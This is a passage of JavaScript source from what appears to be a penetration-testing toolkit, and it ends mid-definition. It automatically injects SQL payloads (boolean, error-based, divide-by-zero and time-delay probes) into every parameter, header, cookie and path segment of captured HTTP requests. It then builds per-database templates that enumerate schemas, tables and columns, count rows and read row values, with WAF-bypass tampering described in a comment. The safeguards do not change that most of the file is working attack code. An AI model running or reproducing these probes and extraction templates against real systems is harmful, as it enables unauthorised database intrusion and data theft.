// ============================================================================
// sqliAutoProbe —— 吃真实数据包，展平「每一个输入位」，按 SQL 子句上下文选姿势，逐位判定注入
// SQL 探针不写数据库，不代表承载它的 HTTP 请求不会产生业务副作用。
// 非常规查询请求需逐条声明业务效果及依据；受控写预算包含基线、探针和复测。
// ============================================================================

// 错误签名只提供线索；类型校验或参数绑定也会生成同样的错误。
const SQLI_ERROR_SIGNATURES = [
  { db: 'mysql',    re: /SQL syntax.*MySQL|You have an error in your SQL syntax|check the manual that corresponds to your (MySQL|MariaDB)|MySqlException|com\.mysql\.jdbc|MySQLSyntaxErrorException|valid MySQL result|Unknown column '[^']+' in|XPATH syntax error/i },
  { db: 'postgres', re: /PostgreSQL.*ERROR|pg_query\(\)|PSQLException|org\.postgresql\.util|invalid input syntax for (type )?(integer|numeric|bigint|boolean)|unterminated quoted string at or near|operator does not exist/i },
  { db: 'mssql',    re: /Microsoft SQL (Server|Native Client)|ODBC SQL Server Driver|SQLServerException|com\.microsoft\.sqlserver|Unclosed quotation mark after the character string|Incorrect syntax near|Conversion failed when converting/i },
  { db: 'oracle',   re: /\bORA-\d{5}\b|Oracle error|quoted string not properly terminated|oracle\.jdbc/i },
  { db: 'sqlite',   re: /SQLite\/JDBCDriver|SQLite\.Exception|System\.Data\.SQLite|SQLITE_ERROR|SQL logic error|unrecognized token:|near ".+": syntax error/i },
  { db: 'divzero',  re: /Divide by zero error encountered|division by zero|ORA-01476|Division by 0/i },
  { db: 'generic',  re: /SQLSTATE\[|\bSQLException\b|JDBCException|Dynamic SQL Error|DB2 SQL error|db2_\w+\(|DMException|达梦|KingbaseES|金仓|人大金仓|GBase/i },
];
function matchSqlError(text) {
  if (!text) return null;
  for (const s of SQLI_ERROR_SIGNATURES) if (s.re.test(text)) return s.db;
  return null;
}

// 路径段用于寻址，显示字符串仅用于取证。键中点号/括号不能拆作结构。
function flattenJsonPositions(node, segments, out) {
  if (node === null || node === undefined) return;
  if (Array.isArray(node)) node.forEach((v, i) => flattenJsonPositions(v, [...segments, i], out));
  else if (typeof node === 'object') for (const k of Object.keys(node)) flattenJsonPositions(node[k], [...segments, k], out);
  else out.push({ segments, path: segments.map(s => `[${JSON.stringify(s)}]`).join(''), value: node });
}
function setJsonByPath(root, segs, value) {
  if (!segs.length) return value;
  const clone = JSON.parse(JSON.stringify(root));
  let cur = clone;
  for (let i = 0; i < segs.length - 1; i++) cur = cur[segs[i]];
  Object.defineProperty(cur, segs[segs.length - 1], { value, enumerable: true, writable: true, configurable: true });
  return clone;
}

// Explicit refusal signals are observations, not an application-specific success parser.
// Unknown/public/shared/echo responses must remain unknown until business effects are checked.
function businessResponseSignals(resp) {
  const denialSignals = [];
  const transport2xx = !!resp && !resp.error && resp.status >= 200 && resp.status < 300;
  let data = resp?.data;
  if (typeof data === 'string') {
    try { data = JSON.parse(data); } catch {
      if (/^\s*(forbidden|unauthorized|not\s*login|not\s+logged\s+in|access\s+denied|未登录|无权限|没有权限|禁止访问)[.!。！\s]*$/i.test(data)) denialSignals.push({ field: 'body', value: data });
    }
  }
  const inspectEnvelope = (obj, prefix = '') => {
    if (!obj || typeof obj !== 'object' || Array.isArray(obj)) return;
    for (const field of ['code', 'status', 'statusCode', 'errorCode', 'resultCode']) {
      const value = obj[field];
      if ([401, 403, '401', '403'].includes(value) || (typeof value === 'string' && /^(forbidden|unauthorized|not_?login|access_?denied)$/i.test(value))) denialSignals.push({ field: prefix + field, value });
    }
    for (const field of ['message', 'msg', 'error', 'error_description']) {
      const value = obj[field];
      if (typeof value === 'string' && /^(forbidden|unauthorized|not\s*login|not\s+logged\s+in|access\s+denied|未登录|无权限|没有权限|禁止访问)[.!。！\s]*$/i.test(value.trim())) denialSignals.push({ field: prefix + field, value });
    }
  };
  inspectEnvelope(data);
  if (data && typeof data === 'object') inspectEnvelope(data.error, 'error.');
  return {
    transport2xx,
    businessDenialSignals: denialSignals,
    businessAccess: denialSignals.length ? 'denied-signal' : 'unknown',
    baselineUsable: transport2xx && !denialSignals.length && !resp.truncated,
  };
}

// A failed/partial/refused response is an unknown observation, never a false predicate.
// Deliberate database errors are only eligible in the dedicated error channel.
function probeResponseQuality(resp, { allowHttpError = false, allowSqlError = false } = {}) {
  const business = businessResponseSignals(resp);
  const issues = [];
  if (!resp || resp.error) issues.push('transport-error');
  if (resp?.truncated) issues.push('truncated-response');
  if (!Number.isFinite(resp?.status) || resp.status < 100) issues.push('missing-http-status');
  else if (resp.status >= 300 && resp.status < 400) issues.push('redirect-response');
  else if ([401, 403].includes(resp.status)) issues.push('http-access-refusal');
  else if (!allowHttpError && !business.transport2xx) issues.push('http-error-response');
  if (business.businessDenialSignals.length) issues.push('business-refusal');
  if (!allowSqlError && matchSqlError(typeof resp?.data === 'string' ? resp.data : JSON.stringify(resp?.data ?? ''))) issues.push('sql-error-response');
  return { usable: !issues.length, issues };
}

function reviewProbeExecution(req, skipWriteMethods = false) {
  const method = String(req.method || 'GET').toUpperCase();
  const conventionalQueryMethod = ['GET', 'HEAD', 'OPTIONS'].includes(method);
  const execution = req.execution;
  const presentText = value => typeof value === 'string' && value.trim().length > 0;
  let deferReason;
  if (!conventionalQueryMethod && skipWriteMethods) deferReason = 'skipWriteMethods=true';
  else if (execution?.effect === 'unknown') deferReason = '业务效果声明为 unknown；先核实重复执行是否产生副作用。';
  else if (execution?.effect === 'query' && !presentText(execution.basis)) deferReason = '查询声明缺少 basis：提供该请求只查询、可重复执行的具体依据。';
  else if (execution?.effect === 'controlled-write' && (!presentText(execution.basis) || !presentText(execution.testObject) || !presentText(execution.recovery) || !Number.isSafeInteger(execution.maxRequests) || execution.maxRequests < 1)) deferReason = '受控写需要 basis、testObject、recovery 和正整数 maxRequests；工具不代执行恢复。';
  else if (execution && !['query', 'controlled-write', 'unknown'].includes(execution.effect)) deferReason = '无效 execution.effect；使用 query、controlled-write 或 unknown。';
  else if (!execution && !conventionalQueryMethod) deferReason = '请求业务效果未声明；非 GET/HEAD/OPTIONS 默认暂缓。查询型 POST 使用 execution:{effect:"query",basis:"具体只查询依据"}，可重复受控写需隔离对象、恢复计划及总请求预算。';
  else if (!execution && pathIsDestructive(new URL(req.url).pathname)) deferReason = '常规查询方法的路径包含状态改变线索；核实实际业务效果后声明 execution。';
  if (!deferReason && execution?.maxRequests !== undefined && (!Number.isSafeInteger(execution.maxRequests) || execution.maxRequests < 1)) deferReason = 'execution.maxRequests 必须是正整数。';
  return { deferReason, requestBudget: execution?.maxRequests ?? Infinity, execution: execution || { effect: 'query-method-candidate', basis: 'Conventional HTTP method only; actual business effects require review.' } };
}

// 位分类 + 豁免名
const SQLI_ORDER_NAMES = new Set(['sort', 'order', 'orderby', 'order_by', 'sortfield', 'sort_field', 'sidx', 'sord', 'orderbycolumn', 'sortname', 'sortorder', 'sortcolumn', 'orderfield']);
const SQLI_LIMIT_NAMES = new Set(['limit', 'offset', 'pagesize', 'page_size', 'rows', 'pagenum', 'page_num', 'page', 'start', 'pageindex', 'page_index', 'size']);
const SQLI_EXEMPT = new Set(['sign', 'signature', 'sig', 'nonce', 'timestamp', 'ts', 'token', 'captcha', 'verifycode', 'verify_code', 'csrf', 'csrftoken', 'csrf_token', 'xsrf', 'recaptcha']);
function sqliClassify(name, value) {
  const n = String(name || '').toLowerCase().replace(/[^a-z0-9]/g, '');
  const s = String(value);
  const isNum = typeof value === 'number' || (s !== '' && /^-?\d+(\.\d+)?$/.test(s.trim()));
  if (SQLI_ORDER_NAMES.has(n) || /^(asc|desc)$/i.test(s.trim())) return 'order';
  if (SQLI_LIMIT_NAMES.has(n) && isNum) return 'limit';
  if (isNum) return 'numeric';
  return 'string';
}

// 姿势库：按子句上下文出探针(family 决定判定逻辑)
function sqliPayloads(kind, orig, dbHint, timeMs) {
  const o = String(orig);
  const sec = Math.max(1, Math.round((timeMs || 3000) / 1000));
  const P = []; const push = (tag, family, payload) => P.push({ tag, family, payload });
  const sleepMy = `SLEEP(${sec})`, sleepPg = `(SELECT 1 FROM PG_SLEEP(${sec}))`, sleepOra = `DBMS_PIPE.RECEIVE_MESSAGE('a',${sec})`;
  if (kind === 'numeric' || kind === 'limit') {
    push('arith', 'arith', `(${o}+1)-1`);
    push('bt', 'boolean-true', `${o} AND 1=1`);
    push('bf', 'boolean-false', `${o} AND 1=2`);
    push('dz-safe', 'divzero-safe', `${o}/1`);
    push('dz-err', 'divzero-err', `${o}/0`);
    push('err', 'error', `${o} AND extractvalue(1,concat(0x7e,version()))`);
    if (dbHint === 'postgres') push('time', 'time', `${o} AND 1=${sleepPg}`);
    else if (dbHint === 'oracle') push('time', 'time', `${o} AND ${sleepOra}`);
    else push('time', 'time', `${o} AND ${sleepMy}`);
  } else if (kind === 'order') {
    push('ord-caseT', 'boolean-true', `${o},(CASE WHEN 1=1 THEN 1 ELSE (SELECT 1 UNION SELECT 2) END)`);
    push('ord-caseF', 'boolean-false', `${o},(CASE WHEN 1=2 THEN 1 ELSE (SELECT 1 UNION SELECT 2) END)`);
    push('err', 'error', `${o},extractvalue(1,concat(0x7e,version()))`);
    if (dbHint === 'postgres') push('time', 'time', `${o},(SELECT 1 FROM PG_SLEEP(${sec}))`);
    else push('time', 'time', `${o},(SELECT ${sleepMy})`);
  } else {
    push('q-odd', 'error', `${o}'`);
    push('q-even', 'closepair-ok', `${o}''`);
    push('dq-odd', 'error', `${o}"`);
    push('bt', 'boolean-true', `${o}' AND '1'='1`);
    push('bf', 'boolean-false', `${o}' AND '1'='2`);
    push('err', 'error', `${o}' AND extractvalue(1,concat(0x7e,version()))-- -`);
    if (dbHint === 'postgres') push('time', 'time', `${o}' AND 1=${sleepPg}-- -`);
    else if (dbHint === 'oracle') push('time', 'time', `${o}' AND 1=${sleepOra}-- -`);
    else push('time', 'time', `${o}' AND ${sleepMy}-- -`);
  }
  return P;
}

async function sqliAutoProbe(args) {
  const {
    requests, fromTraffic, dbHint = 'auto',
    includeHeaders = true, includeCookies = false, includePathNumeric = true,
    exemptNames = [], maxPositionsPerRequest = 30,
    timeBlindMs = 3000, timeConfirm = true,
    rateLimit, timeout = 15000, allowInsecure = true, proxy,
    skipWriteMethods = false,
  } = args || {};

  const exempt = new Set([...SQLI_EXEMPT, ...(exemptNames || []).map(x => String(x).toLowerCase().replace(/[^a-z0-9]/g, ''))]);
  const HEADER_INJECT = ['X-Forwarded-For', 'X-Real-IP', 'X-Client-IP', 'X-Forwarded-Host', 'Referer', 'User-Agent', 'X-Originating-IP', 'CF-Connecting-IP', 'True-Client-IP'];
  const rlGap = Number(rateLimit) > 0 ? 1000 / Number(rateLimit) : 0;
  // 节流放在计时之外 + 不让 sendHttpRequest 内部再 sleep → 时间盲测量纯净
  const timedSend = async (a) => {
    if (rlGap) await sleep(rlGap);
    const t0 = Date.now();
    // One budgeted attempt must not hide extra redirected business requests.
    const r = await sendHttpRequest({ ...a, rateLimit: undefined, timeout, allowInsecure, proxy, followRedirects: false, maxRedirects: 0, maxBytes: 65536 });
    return { r, ms: Date.now() - t0 };
  };
  const bodyText = (r) => { if (!r) return ''; if (r.error) return String(r.error); return typeof r.data === 'string' ? r.data : JSON.stringify(r.data || ''); };

  // 1) 组装 requests
  let reqs = [];
  if (Array.isArray(requests) && requests.length) reqs = requests.slice();
  else if (fromTraffic) {
    try {
      const q = await trafficQuery({ ...fromTraffic, limit: fromTraffic.limit || 20 });
      for (const e of (q && q.entries ? q.entries : [])) {
        let full = e; const id = e.id || e.ID;
        if (id) { try { const g = await trafficGet({ id, apiBase: fromTraffic.apiBase, authHeader: fromTraffic.authHeader }); if (g && !g.error) full = g.entry || g; } catch {} }
        const url = full.url || full.URL || full.full_url; if (!url) continue;
        reqs.push({ method: full.method || full.Method || 'GET', url, headers: full.request_headers || full.req_headers || full.requestHeaders || {}, body: full.request_body || full.req_body || full.requestBody || '' });
      }
    } catch (err) { return { error: `fromTraffic 拉包失败: ${err.message}. 可直接用 requests[] 传原始请求。` }; }
  } else return { error: 'Provide requests[] (each {method,url,headers?,body?,contentType?}) or fromTraffic{host?,search?,limit?}.' };
  if (!reqs.length) return { error: 'no requests to probe' };

  const out = []; let totalAttempts = 0, attemptedPositions = 0, usableBaselines = 0, totalPositions = 0, candidate = 0, signal = 0, deferredReqs = 0;

  for (const req of reqs) {
    const method = String(req.method || 'GET').toUpperCase();
    const url = req.url; if (!url) continue;
    let U; try { U = new URL(url); } catch { out.push({ request: `${method} ${url}`, status: 'skipped', reason: 'bad url', requestAttempts: 0, positionsTested: 0 }); continue; }
    const { deferReason, requestBudget, execution } = reviewProbeExecution(req, skipWriteMethods);
    if (deferReason) { out.push({ request: `${method} ${url}`, status: 'deferred', reason: deferReason, requestAttempts: 0, positionsTested: 0 }); deferredReqs++; continue; }
    let requestAttempts = 0;
    const sendWithinBudget = async a => {
      if (requestAttempts >= requestBudget) return null;
      requestAttempts++; totalAttempts++;
      return timedSend(a);
    };

    const origHeaders = { ...(req.headers || {}) };
    const origBody = req.body ?? '';
    const ct = String(req.contentType || origHeaders['Content-Type'] || origHeaders['content-type'] || '').toLowerCase();
    const positions = [];

    // query 位
    for (const [k, v] of U.searchParams.entries()) {
      if (exempt.has(k.toLowerCase().replace(/[^a-z0-9]/g, ''))) continue;
      positions.push({ where: 'query', name: k, value: v, apply: (pl) => { const u = new URL(url); u.searchParams.set(k, pl); return { url: u.toString(), headers: origHeaders, body: origBody }; } });
    }
    // body 位(GET/HEAD 发不出 body → 跳过)
    if (!['GET', 'HEAD'].includes(method) && origBody) {
      let bj = null, bf = null;
      const trimmed = origBody.trim();
      if (ct.includes('application/json') || trimmed.startsWith('{') || trimmed.startsWith('[')) { try { bj = JSON.parse(origBody); } catch {} }
      if (!bj && (ct.includes('x-www-form-urlencoded') || /^[^=&\s]+=[^&]*(&[^=&\s]+=[^&]*)*$/.test(trimmed))) bf = new URLSearchParams(origBody);
      if (bj) {
        const leaves = []; flattenJsonPositions(bj, [], leaves);
        for (const lf of leaves) {
          const last = String(lf.segments.at(-1) ?? '').replace(/[^a-z0-9]/gi, '').toLowerCase();
          if (exempt.has(last)) continue;
          positions.push({ where: 'json', name: lf.path, leafName: lf.segments.at(-1), pathSegments: lf.segments, value: lf.value, apply: (pl) => ({ url, headers: { ...origHeaders, 'Content-Type': 'application/json' }, body: JSON.stringify(setJsonByPath(bj, lf.segments, pl)) }) });
        }
      } else if (bf) {
        for (const [k, v] of bf.entries()) {
          if (exempt.has(k.toLowerCase().replace(/[^a-z0-9]/g, ''))) continue;
          positions.push({ where: 'form', name: k, value: v, apply: (pl) => { const f = new URLSearchParams(origBody); f.set(k, pl); return { url, headers: { ...origHeaders, 'Content-Type': 'application/x-www-form-urlencoded' }, body: f.toString() }; } });
        }
      }
    }
    // header 位
    if (includeHeaders) for (const hn of HEADER_INJECT) positions.push({ where: 'header', name: hn, value: origHeaders[hn] || '1', apply: (pl) => ({ url, headers: { ...origHeaders, [hn]: pl }, body: origBody }) });
    // Cookie 变体替换目标值；基线始终使用原请求，不拼接原值两次。
    if (includeCookies) {
      const cs = origHeaders['Cookie'] || origHeaders['cookie'] || '';
      if (cs) {
        const pairs = cs.split(';').map(s => s.trim()).filter(s => s.indexOf('=') > 0).map(s => { const i = s.indexOf('='); return [s.slice(0, i), s.slice(i + 1)]; });
        for (const [ck, cv] of pairs) {
          if (exempt.has(ck.toLowerCase().replace(/[^a-z0-9]/g, ''))) continue;
          const cookieHeader = Object.keys(origHeaders).find(k => k.toLowerCase() === 'cookie') || 'Cookie';
          positions.push({ where: 'cookie', name: ck, value: cv, apply: (pl) => ({ url, headers: { ...origHeaders, [cookieHeader]: pairs.map(([a, b]) => a === ck ? `${a}=${pl}` : `${a}=${b}`).join('; ') }, body: origBody }) });
        }
      }
    }
    // path 数字段
    if (includePathNumeric) { const segs = U.pathname.split('/'); segs.forEach((s, idx) => { if (/^\d+$/.test(s)) positions.push({ where: 'path', name: `seg[${idx}]`, value: s, apply: (pl) => { const s2 = segs.slice(); s2[idx] = encodeURIComponent(pl); const u = new URL(url); u.pathname = s2.join('/'); return { url: u.toString(), headers: origHeaders, body: origBody }; } }); }); }

    const limited = positions.slice(0, maxPositionsPerRequest);
    const rep = { request: `${method} ${url}`, execution, positionsFound: positions.length, positionsPlanned: limited.length, positionsAttempted: 0, positionsWithUsableBaseline: 0, positionsTested: 0, requestAttempts: 0, positionResults: [], findings: [] };

    for (const pos of limited) {
      const position = `${pos.where}:${pos.name}`;
      const result = { position, ...(pos.pathSegments ? { pathSegments: pos.pathSegments } : {}), stage: 'not-executed', verdict: 'UNTESTED', signals: [], probes: [] };
      rep.positionResults.push(result);
      const baseReq = { method, url, headers: origHeaders, body: origBody, contentType: req.contentType };
      const baselineSent = await sendWithinBudget(baseReq);
      if (!baselineSent) { result.reason = 'request-budget-exhausted'; continue; }
      attemptedPositions++; rep.positionsAttempted++;
      const { r: bR, ms: bMs } = baselineSent;
      const bText = bodyText(bR), bLen = bText.length, bStatus = bR.status || 0, baseErr = matchSqlError(bText);
      const baselineSignals = businessResponseSignals(bR);
      if (baseErr) baselineSignals.baselineUsable = false;
      result.baseline = { status: bStatus, len: bLen, ms: bMs, ...baselineSignals, request: baseReq, response: bR };
      if (!baselineSignals.baselineUsable || baseErr) {
        result.stage = 'baseline-rejected'; result.reason = bR.error ? 'transport-error' : baseErr ? 'baseline-error-signature' : 'baseline-not-usable';
        continue;
      }
      usableBaselines++; rep.positionsWithUsableBaseline++;
      const kind = sqliClassify(pos.leafName ?? pos.name, pos.value);
      result.kind = kind; result.stage = 'baseline-usable';
      const payloads = sqliPayloads(kind, pos.value, dbHint, timeBlindMs);
      const probes = []; const fam = {};
      for (const p of payloads) {
        let rq;
        try { rq = pos.apply(p.payload); } catch (error) { result.stage = 'position-error'; result.reason = error.message; break; }
        const probeRequest = { method, url: rq.url, headers: rq.headers, body: rq.body, contentType: req.contentType };
        const sent = await sendWithinBudget(probeRequest);
        if (!sent) { result.stage = 'partial-budget'; result.reason = 'request-budget-exhausted'; break; }
        const { r, ms } = sent;
        const t = bodyText(r);
        const rec = { tag: p.tag, family: p.family, payload: p.payload, status: r.status || 0, len: t.length, ms, errDb: matchSqlError(t), ...businessResponseSignals(r), responseQuality: probeResponseQuality(r, { allowHttpError: !!matchSqlError(t), allowSqlError: true }), request: probeRequest, response: r };
        probes.push(rec); fam[p.family] = rec;
      }
      result.probes = probes;
      if (probes.some(r => !r.responseQuality.usable) && result.stage === 'baseline-usable') {
        result.stage = 'probe-response-incomplete'; result.reason = 'unusable-probe-response';
      }

      const signals = []; let verdict = 'NO_SIGNAL';
      // error-based：任何非 closepair-ok 探针命中报错招牌，而 baseline 无
      const errHit = probes.find(r => r.responseQuality.usable && r.errDb && r.family !== 'closepair-ok' && !baseErr);
      if (errHit) signals.push(`error-signature(${errHit.errDb}) via ${errHit.tag}`);
      // 字符串闭合配对：单引号破闭合报错/异常，配平恢复
      const qo = probes.find(r => r.tag === 'q-odd'), qe = probes.find(r => r.tag === 'q-even');
      if (qo?.responseQuality.usable && qe?.baselineUsable) { const oddBroke = qo.errDb || (qo.status >= 500 && bStatus < 500) || (Math.abs(qo.len - bLen) / Math.max(bLen, 1) > 0.3); const evenOk = !qe.errDb && qe.status === bStatus && (Math.abs(qe.len - bLen) / Math.max(bLen, 1) <= 0.1); if (oddBroke && evenOk) signals.push('quote-pair-differential(单引号与配对引号响应不同;需排除校验)'); }
      // boolean：真≈基线 且 假显著不同
      const bt = fam['boolean-true'], bf2 = fam['boolean-false'];
      if (bt && bf2) { const tClose = bt.baselineUsable && !bt.errDb && bt.status === bStatus && Math.abs(bt.len - bLen) / Math.max(bLen, 1) <= 0.05; const fDiff = bf2.baselineUsable && !bf2.errDb && bf2.status === bStatus && Math.abs(bf2.len - bt.len) / Math.max(bt.len, 1) > 0.15; if (tClose && fDiff) signals.push('boolean-differential(真≈基线,假响应不同;需核实查询语义)'); }
      // arith(仅数字位，supporting)
      const ar = fam['arith']; if (ar && kind === 'numeric' && ar.baselineUsable && !ar.errDb && ar.status === bStatus && Math.abs(ar.len - bLen) / Math.max(bLen, 1) <= 0.05) signals.push('arith-response-match(算式探针与基线响应长度接近;不证明算式执行)');
      // divzero
      const dz = fam['divzero-err'], ds = fam['divzero-safe'];
      if (dz?.responseQuality.usable && ds?.baselineUsable) { const dzBroke = dz.errDb || (dz.status >= 500 && bStatus < 500) || (Math.abs(dz.len - ds.len) / Math.max(ds.len, 1) > 0.3); const dsOk = !ds.errDb && ds.status === bStatus; if (dzBroke && dsOk) signals.push(`divzero(/0异常//1正常${dz.errDb ? `,库=${dz.errDb}` : ''};MySQL查询除零返NULL不报错)`); }
      // time-based：用「非延时探针的最小往返」当快基线，规避首包冷启动/TLS 握手污染 baseline 造成漏报
      const tm = fam['time'];
      if (tm && tm.baselineUsable && !tm.errDb) {
        const fastMs = Math.min(bMs, ...probes.filter(r => r.family !== 'time' && r.baselineUsable && !r.errDb).map(r => r.ms));
        const gap = tm.ms - fastMs;
        if (gap > timeBlindMs * 0.6) {
          if (timeConfirm) {
            const tp = payloads.find(x => x.family === 'time'); const rq = pos.apply(tp.payload);
            const sent = await sendWithinBudget({ method, ...rq, contentType: req.contentType });
            if (!sent) { result.stage = 'partial-budget'; result.reason = 'timing-confirmation-budget-exhausted'; signals.push(`time-suspect(延时~${Math.round(gap)}ms,预算不足未复测)`); }
            else {
            const { r: cr, ms: cms } = sent;
            const responseQuality = probeResponseQuality(cr);
            result.confirmation = { request: { method, ...rq, contentType: req.contentType }, response: cr, ms: cms, responseQuality, reproduced: responseQuality.usable ? cms - fastMs > timeBlindMs * 0.6 : null };
            if (!responseQuality.usable) {
              if (!['partial-budget', 'position-error'].includes(result.stage)) result.stage = 'confirmation-incomplete';
              result.reason = 'unusable-timing-confirmation';
              signals.push(`time-suspect(延时~${Math.round(gap)}ms,复测响应不可用;结果未知)`);
            } else if (result.confirmation.reproduced) signals.push(`time-differential(延时~${Math.round(gap)}ms,复测复现;需排除限速和业务延时)`);
            else signals.push(`time-suspect(延时~${Math.round(gap)}ms,复测未复现)`);
            }
          } else signals.push(`time-suspect(延时~${Math.round(gap)}ms,未复测)`);
        }
      }

      // CANDIDATE is paired response/timing evidence, not an established SQL execution result.
      // A validation error, quote difference or arithmetic-sized response remains a SIGNAL.
      if (signals.some(s => /^boolean-differential|^time-differential/.test(s))) { verdict = 'CANDIDATE'; candidate++; }
      else if (signals.length > 0) { verdict = 'SIGNAL'; signal++; }
      result.signals = signals;
      const completed = probes.length === payloads.length && !['partial-budget', 'position-error', 'probe-response-incomplete', 'confirmation-incomplete'].includes(result.stage);
      result.verdict = !completed && !signals.length ? 'UNTESTED' : verdict;
      if (completed) { result.stage = 'probes-completed'; totalPositions++; rep.positionsTested++; }
      if (signals.length) rep.findings.push({ position, kind, verdict, stage: result.stage, signals, evidencePositionIndex: rep.positionResults.length - 1, baseline: { status: bStatus, len: bLen, ms: bMs }, probes: probes.map(r => ({ tag: r.tag, payload: r.payload, status: r.status, len: r.len, ms: r.ms, err: r.errDb || undefined })) });
    }
    rep.requestAttempts = requestAttempts;
    out.push(rep);
  }

  return {
    summary: { requests: reqs.length, deferredRequests: deferredReqs, requestAttempts: totalAttempts, positionsAttempted: attemptedPositions, positionsWithUsableBaseline: usableBaselines, positionsTested: totalPositions, candidate, signal },
    note: 'CANDIDATE/SIGNAL 均不是已确认可利用漏洞。数据库错误也可能来自类型转换、参数绑定或校验；差分/延时须独立验证查询语义与实际影响。baselineUsable 仅表示传输成功且未观察到明确业务拒绝/截断，不证明有效身份、对象归属或业务成功。positionsTested 仅计完整探针序列，不表示业务验证完成。NO_SIGNAL 不证明无漏洞。返回的请求/响应证据位于 positionResults，findings 用 evidencePositionIndex 引用。',
    redline: 'SQL 探针无写语句，但 HTTP 业务副作用需独立审查。未知效果请求暂缓；查询 POST 需依据；受控写需隔离测试对象、恢复计划和覆盖基线/探针/复测的请求预算。恢复及终态核验由调用方执行。',
    dbHint, results: out,
  };
}

// ============================================================================
// sqliProvePoc —— 确认注入后的【受控最小取证】(和 sqliAutoProbe 配对:那个找,这个证危害)
// 无自由 SQL 口子:调用方只选结构化 intent,payload 全由工具按库方言模板内部生成 → 批量脱库在设计上不可能。
// intent 白名单:fingerprint(库名/版本/user) / count-tables / count-rows(COUNT 证规模,不读任何行) /
//   count-columns / list-tables / list-columns(元数据名);sample-proof 是唯一读真实行值的口,默认关,
//   开了也硬顶 maxRows(1)×maxCols(4) 且强制打码。信道优先级 error>union>boolean(零泄露盲注)>time。
//   COUNT 走盲注二分——「一字节真实数据不读」也能证「这表有 123 万行」。
// WAF:被拦(403/406/拦截页/招牌)时自动挑一套只读 tamper(大小写//**/替空格//*!50000*/内联/=→LIKE)全局锁定绕过。
// ============================================================================
function proveHex(s) { const h = Buffer.from(String(s), 'utf8').toString('hex'); return h ? '0x' + h : "''"; }
// 不用 `||` 做字符串拼接(用户禁令:MySQL 下 `||` 是逻辑或,易被误读为放宽条件)。
// PG: concat() 变参;Oracle: CONCAT 只吃 2 参 → 左嵌套。
function proveChrPg(s) { const cs = String(s).split('').map((c) => `chr(${c.charCodeAt(0)})`); return cs.length ? `concat(${cs.join(',')})` : "''"; }
function proveChrOra(s) { const cs = String(s).split('').map((c) => `CHR(${c.charCodeAt(0)})`); return cs.length ? cs.reduce((a, b) => `CONCAT(${a},${b})`) : "''"; }
function proveCharSqlite(s) { const cs = String(s).split('').map((c) => c.charCodeAt(0)); return cs.length ? `char(${cs.join(',')})` : "''"; }
function proveIdent(s) { const v = String(s); if (!/^[A-Za-z0-9_$.]+$/.test(v)) throw new Error(`非法标识符(仅允许[A-Za-z0-9_$.]):${v}`); return v; }
function proveIdentSafe(s) { return /^[A-Za-z0-9_$.]+$/.test(String(s || '')) ? String(s) : null; }
function proveMask(v) { if (v === null || v === undefined) return null; const s = String(v); if (s.length <= 2) return '**'; if (s.length <= 4) return s[0] + '***'; return s.slice(0, 2) + '***' + s.slice(-2); }

// 各库方言:元数据表达式(boolean 盲注通用) + 报错/union/延时(按库支持度)
const PROVE_DIALECT = {
  mysql: {
    db: 'database()', ver: 'version()', usr: 'current_user()', curSchema: 'database()',
    strlen: (e) => `LENGTH((${e}))`,
    charat: (e, p) => `ASCII(SUBSTRING((${e}),${p},1))`,
    countTables: (sc) => `(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=${sc})`,
    countCols: (t, sc) => `(SELECT COUNT(*) FROM information_schema.columns WHERE table_name=${t} AND table_schema=${sc})`,
    countRows: (t) => `(SELECT COUNT(*) FROM ${t})`,
    nthTable: (k, sc) => `(SELECT table_name FROM information_schema.tables WHERE table_schema=${sc} ORDER BY table_name LIMIT ${k},1)`,
    nthCol: (k, t, sc) => `(SELECT column_name FROM information_schema.columns WHERE table_name=${t} AND table_schema=${sc} ORDER BY ordinal_position LIMIT ${k},1)`,
    nthVal: (k, col, t) => `(SELECT ${col} FROM ${t} LIMIT ${k},1)`,
    errWrap: (e) => `extractvalue(1,concat(0x7e,(${e}),0x7e))`,
    errRe: /~([^~']+)/,
    concatMark: (e) => `concat(0x7e,(${e}),0x7e)`,
    timeIf: (c, s) => `IF((${c}),SLEEP(${s}),0)`,
    strConst: proveHex, supportsErr: true, supportsUnion: true,
  },
  postgres: {
    db: 'current_database()', ver: 'version()', usr: 'current_user', curSchema: 'current_schema()',
    strlen: (e) => `LENGTH((${e})::text)`,
    charat: (e, p) => `ASCII(SUBSTRING((${e})::text FROM ${p} FOR 1))`,
    countTables: (sc) => `(SELECT COUNT(*) FROM information_schema.tables WHERE table_schema=${sc})`,
    countCols: (t, sc) => `(SELECT COUNT(*) FROM information_schema.columns WHERE table_name=${t} AND table_schema=${sc})`,
    countRows: (t) => `(SELECT COUNT(*) FROM ${t})`,
    nthTable: (k, sc) => `(SELECT table_name FROM information_schema.tables WHERE table_schema=${sc} ORDER BY table_name LIMIT 1 OFFSET ${k})`,
    nthCol: (k, t, sc) => `(SELECT column_name FROM information_schema.columns WHERE table_name=${t} AND table_schema=${sc} ORDER BY ordinal_position LIMIT 1 OFFSET ${k})`,
    nthVal: (k, col, t) => `(SELECT ${col} FROM ${t} LIMIT 1 OFFSET ${k})`,
    errWrap: (e) => `CAST((${e}) AS INT)`,
    errRe: /invalid input syntax for (?:type )?integer:\s*"([^"]*)"/i,
    timeIf: (c, s) => `(CASE WHEN (${c}) THEN (SELECT 1 FROM PG_SLEEP(${s})) ELSE 0 END)`,
    strConst: proveChrPg, supportsErr: true, supportsUnion: false,
  },
  mssql: {
    db: 'DB_NAME()', ver: '@@version', usr: 'SYSTEM_USER', curSchema: null,
    strlen: (e) => `LEN((${e}))`,
    charat: (e, p) => `UNICODE(SUBSTRING((${e}),${p},1))`,
    countTables: () => `(SELECT COUNT(*) FROM information_schema.tables)`,
    countCols: (t) => `(SELECT COUNT(*) FROM information_schema.columns WHERE table_name=${t})`,
    countRows: (t) => `(SELECT COUNT(*) FROM ${t})`,
    nthTable: (k) => `(SELECT table_name FROM information_schema.tables ORDER BY table_name OFFSET ${k} ROWS FETCH NEXT 1 ROWS ONLY)`,
    nthCol: (k, t) => `(SELECT column_name FROM information_schema.columns WHERE table_name=${t} ORDER BY ordinal_position OFFSET ${k} ROWS FETCH NEXT 1 ROWS ONLY)`,
    nthVal: (k, col, t) => `(SELECT ${col} FROM ${t} ORDER BY 1 OFFSET ${k} ROWS FETCH NEXT 1 ROWS ONLY)`,
    errWrap: (e) => `CONVERT(INT,(${e}))`,
    errRe: /(?:value|string) '([^']*)' to data type int|Conversion failed when converting.*?'([^']*)'/i,
    timeIf: null,
    strConst: proveHex, supportsErr: true, supportsUnion: false,
  },
  oracle: {
